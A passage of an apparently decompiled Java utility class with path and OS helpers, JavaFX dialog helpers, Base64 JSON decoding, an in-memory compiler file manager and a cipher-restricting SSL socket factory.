        }
        if (!path.endsWith("/")) {
            path = path + "/";
        }
        if (Utils.isWindowsPath(path)) {
            path = path.substring(0, 1).toUpperCase() + path.substring(1);
        }
        return path;
    }

    public static boolean isWindowsPath(String path) {
        return path.length() > 1 && path.substring(0, 2).matches("^[a-zA-Z]:");
    }

    public static String getRootPath(String path) {
        String rootPath = "/";
        if (Utils.isWindowsPath(path)) {
            rootPath = Utils.formatPath(path.substring(0, 2));
        }
        return rootPath;
    }

    public static String getContextPath(String url) {
        String result = "/";
        try {
            int pos;
            URI u = new URI(url);
            String path = u.normalize().getPath();
            if (path.startsWith("/")) {
                path = path.substring(1);
            }
            if ((pos = path.indexOf("/")) > 0) {
                result = "/" + path.substring(0, pos + 1);
            }
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    public static boolean isWindows(Map<String, String> basicInfoMap) {
        String osInfo = basicInfoMap.get("osInfo");
        return osInfo.indexOf("windows") >= 0 || osInfo.indexOf("winnt") >= 0;
    }

    public static int getOSType(String osInfo) {
        int osType = -1;
        if (osInfo.indexOf("windows") >= 0 || osInfo.indexOf("winnt") >= 0) {
            osType = Constants.OS_TYPE_WINDOWS;
        } else if (osInfo.indexOf("linux") >= 0) {
            osType = Constants.OS_TYPE_LINUX;
        } else if (osInfo.indexOf("mac") >= 0) {
            osType = Constants.OS_TYPE_MAC;
        }
        return osType;
    }

    public static void showErrorMessage(String title, String msg) {
        Alert alert = Utils.getAlert(Alert.AlertType.ERROR);
        alert.setTitle(title);
        alert.setHeaderText("");
        alert.setContentText(msg);
        alert.show();
    }

    public static void showInfoMessage(String title, String msg) {
        Alert alert = Utils.getAlert(Alert.AlertType.INFORMATION);
        alert.setTitle(title);
        alert.setHeaderText("");
        alert.setContentText(msg);
        alert.show();
    }

    public static Optional<ButtonType> showConfirmMessage(String title, String msg) {
        Alert confirmDialog = Utils.getAlert(Alert.AlertType.CONFIRMATION);
        confirmDialog.setResizable(true);
        confirmDialog.setHeaderText("");
        confirmDialog.setTitle(title);
        confirmDialog.setContentText(msg);
        Optional<ButtonType> result = confirmDialog.showAndWait();
        return result;
    }

    public static String showInputBox(String title, String header, String inputLabel, String defaultValue) {
        Alert alert = new Alert(Alert.AlertType.INFORMATION);
        Window window = alert.getDialogPane().getScene().getWindow();
        window.setOnCloseRequest(event -> window.hide());
        alert.setTitle(title);
        alert.setHeaderText(header);
        TextField inputText = new TextField(defaultValue);
        GridPane inputPane = new GridPane();
        inputPane.setMaxWidth(Double.MAX_VALUE);
        inputPane.add(new Label(inputLabel), 0, 0);
        inputPane.add(inputText, 1, 0);
        inputPane.setHgap(20.0);
        alert.getDialogPane().setContent(inputPane);
        alert.setResult(null);
        Optional result = alert.showAndWait();
        if (result.isPresent()) {
            String inputValue = inputText.getText().trim();
            return inputValue;
        }
        return null;
    }

    public static String getOrDefault(JSONObject obj, String key, Class type) {
        String result = "";
        if (obj.has(key)) {
            result = obj.get(key).toString();
        } else if (type == String.class) {
            result = "";
        } else if (type == Integer.TYPE) {
            result = "0";
        }
        return result;
    }

    public static String getBaseUrl(String urlStr) {
        String result = urlStr;
        try {
            URL url = new URL(urlStr);
            int port = url.getPort();
            result = port == -1 ? url.getProtocol() + "://" + url.getHost() : url.getProtocol() + "://" + url.getHost() + ":" + url.getPort();
        } catch (MalformedURLException e) {
            e.printStackTrace();
        }
        return result;
    }

    public static byte[] replaceBytes(byte[] src, byte[] find, byte[] replace) {
        String replaced = Utils.cutBrackets(Arrays.toString(src)).replace(Utils.cutBrackets(Arrays.toString(find)), Utils.cutBrackets(Arrays.toString(replace)));
        return Arrays.stream(replaced.split(", ")).map(Byte::valueOf).collect(Utils.toByteArray());
    }

    private static String cutBrackets(String s) {
        return s.substring(1, s.length() - 1);
    }

    private static Collector<Byte, ?, byte[]> toByteArray() {
        return Collector.of(ByteArrayOutputStream::new, ByteArrayOutputStream::write, (baos1, baos2) -> {
            try {
                baos2.writeTo((OutputStream)baos1);
                return baos1;
            } catch (IOException e) {
                throw new UncheckedIOException(e);
            }
        }, ByteArrayOutputStream::toByteArray, new Collector.Characteristics[0]);
    }

    public static JSONObject JsonAndDecode(String jsonStr) {
        JSONObject jsonObject = new JSONObject(jsonStr);
        for (String key : jsonObject.keySet()) {
            jsonObject.put(key, new String(Base64.getDecoder().decode(jsonObject.getString(key))));
        }
        return jsonObject;
    }

    public static JSONObject DecodeJsonObj(JSONObject jsonObj) {
        for (String key : jsonObj.keySet()) {
            jsonObj.put(key, new String(Base64.getDecoder().decode(jsonObj.getString(key))));
        }
        return jsonObj;
    }

    public static <T> T[] appendArray(T[] arr, T value) {
        int oldLength = arr.length;
        T[] newArr = Arrays.copyOf(arr, arr.length + 1);
        newArr[oldLength] = value;
        return newArr;
    }

    public static JSONObject DecodeAndJson(String jsonStr) {
        String decodedJson = new String(Base64.getDecoder().decode(jsonStr));
        JSONObject jsonObject = new JSONObject(decodedJson);
        return jsonObject;
    }

    public static Object getLastOfList(List list) {
        int size = list.size();
        return list.get(size - 1);
    }

    public static int getUrlPort(URL url) {
        int port = url.getPort();
        if (port == -1) {
            port = url.getDefaultPort();
        }
        return port;
    }

    public static class MyJavaFileManager
    extends ForwardingJavaFileManager<JavaFileManager> {
        protected MyJavaFileManager(JavaFileManager fileManager) {
            super(fileManager);
        }

        @Override
        public JavaFileObject getJavaFileForInput(JavaFileManager.Location location, String className, JavaFileObject.Kind kind) throws IOException {
            JavaFileObject javaFileObject = (JavaFileObject)fileObjects.get(className);
            if (javaFileObject == null) {
                super.getJavaFileForInput(location, className, kind);
            }
            return javaFileObject;
        }

        @Override
        public JavaFileObject getJavaFileForOutput(JavaFileManager.Location location, String qualifiedClassName, JavaFileObject.Kind kind, FileObject sibling) throws IOException {
            MyJavaFileObject javaFileObject = new MyJavaFileObject(qualifiedClassName, kind);
            fileObjects.put(qualifiedClassName, javaFileObject);
            return javaFileObject;
        }
    }

    private static class MySSLSocketFactory
    extends SSLSocketFactory {
        private SSLSocketFactory sf = null;
        private String[] enabledCiphers = null;

        private MySSLSocketFactory(SSLSocketFactory sf, String[] enabledCiphers) {
            this.sf = sf;
            this.enabledCiphers = enabledCiphers;
        }

        private Socket getSocketWithEnabledCiphers(Socket socket) {
            if (this.enabledCiphers != null && socket != null && socket instanceof SSLSocket) {
                ((SSLSocket)socket).setEnabledCipherSuites(this.enabledCiphers);
            }
            return socket;
        }

        @Override
        public Socket createSocket(Socket s, String host, int port, boolean autoClose) throws IOException {
            return this.getSocketWithEnabledCiphers(this.sf.createSocket(s, host, port, autoClose));
        }

        @Override
        public String[] getDefaultCipherSuites() {
            return this.sf.getDefaultCipherSuites();
        }

        @Override
        public String[] getSupportedCipherSuites() {
            if (this.enabledCiphers == null) {
                return this.sf.getSupportedCipherSuites();
            }
            return this.enabledCiphers;
        }

        @Override
        public Socket createSocket(String host, int port) throws IOException, UnknownHostException {
            return this.getSocketWithEnabledCiphers(this.sf.createSocket(host, port));
        }

        @Override
        public Socket createSocket(InetAddress address, int port) throws IOException {
            return this.getSocketWithEnabledCiphers(this.sf.createSocket(address, port));
        }

        @Override
        public Socket createSocket(String host, int port, InetAddress localAddress, int localPort) throws IOException, UnknownHostException {
            return this.getSocketWithEnabledCiphers(this.sf.createSocket(host, port, localAddress, localPort));
        }

        @Override
        public Socket createSocket(InetAddress address, int port, InetAddress localaddress, int localport) throws IOException {
            return this.getSocketWithEnabledCiphers(this.sf.createSocket(address, port, localaddress, localport));
        }
    }

    public static class MyJavaFileObject
    extends SimpleJavaFileObject {
        private String source;
        private ByteArrayOutputStream outPutStream;

        public MyJavaFileObject(String name, String source2) {
            super(URI.create("String:///" + name + JavaFileObject.Kind.SOURCE.extension), JavaFileObject.Kind.SOURCE);
            this.source = source2;
        }

        public MyJavaFileObject(String name, JavaFileObject.Kind kind) {
            super(URI.create("String:///" + name + kind.extension), kind);
            this.source = null;
        }

        @Override
        public CharSequence getCharContent(boolean ignoreEncodingErrors) {
            if (this.source == null) {
                throw new IllegalArgumentException("source == null");
            }
            return this.source;
        }

        @Override
        public OutputStream openOutputStream() throws IOException {
            this.outPutStream = new ByteArrayOutputStream();
            return this.outPutStream;
        }

        public byte[] getCompiledBytes() {
            return this.outPutStream.toByteArray();
        }
    }
}

